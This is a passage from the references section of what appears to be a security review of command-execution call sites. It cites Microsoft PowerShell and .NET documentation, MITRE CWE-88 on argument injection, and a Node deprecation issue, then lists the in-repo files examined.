12. **Microsoft Learn — `Invoke-Expression`.** https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression — the freeform-input caution and the "call operator is a safer method" note. Tier: **primary**.
13. **Microsoft Learn — `ProcessStartInfo.ArgumentList` (.NET).** https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.processstartinfo.argumentlist — "Strings added to the list don't need to be previously escaped"; escapes and internally builds the single OS string; mutually exclusive with `Arguments`; untrusted-data security note. Tier: **primary**.
14. **MITRE — CWE-88: Improper Neutralization of Argument Delimiters in a Command ('Argument Injection').** https://cwe.mitre.org/data/definitions/88.html — the distinction from CWE-78, and the "use functions that support specifying independent arguments, e.g. as an array" mitigation. Tier: **primary**.
15. **Storybook issue #32376, "Node 24 reports warning DEP0190"** (and parallel reports in nodejs/help #5072, astro #14139). https://github.com/storybookjs/storybook/issues/32376 — field evidence that DEP0190 surfaces on Node 24+; used only to caveat the version claim, never load-bearing. Tier: **scraped**.

**In-repo call sites read this session (not sources — subjects):** `jarvis-ui/apps/web/app/api/goals/[slug]/run/route.ts`, `jarvis-ui/apps/web/lib/vault.ts`, `jarvis-ui/apps/web/lib/goalsWrite.ts`, `jarvis-reels/enqueue.mjs`, `bin/agents/reel-nightly.ps1`, `bin/loops/lib/goals-lib.ps1`, `bin/loops/agent-loop.ps1`, `bin/loops/goal-runner.ps1`, `bin/service-launch.ps1`, `jarvis-voice/jarvis_voice/shell_exec.py`.
